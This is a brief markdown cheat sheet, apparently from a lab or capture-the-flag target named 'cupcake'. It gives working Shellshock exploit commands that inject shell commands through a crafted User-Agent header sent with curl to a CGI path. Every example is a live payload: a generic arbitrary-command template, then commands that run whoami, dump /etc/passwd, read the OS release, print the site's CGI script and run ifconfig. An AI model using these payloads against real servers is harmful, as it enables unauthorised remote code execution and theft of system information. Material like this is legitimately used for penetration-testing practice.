Using Shellshock (which confuses bash into executing code after certain characters) against cupcake:

` curl -H 'User-Agent: () { :; }; echo ; echo ; <command(s)>' bash -s :'' http://<ip>/<directory> `

## Examples

### Whoami 
` curl -H 'User-Agent: () { :; }; echo ; echo ; /usr/bin/whoami' bash -s :'' http://<ip>/<directory> `

### OS Release
` curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/redhat-release' bash -s :'' http://<ip>/<directory> `

### Dump /etc/passwd
` curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' bash -s :'' http://<ip>/<directory> `

### Show code of site
` curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat status' bash -s :'' http://<ip>/cgi-bin/status `

### Show ifconfig
` curl -H 'User-Agent: () { :; }; echo ; echo ; /sbin/ifconfig' bash -s :'' http://<ip>/<directory> `
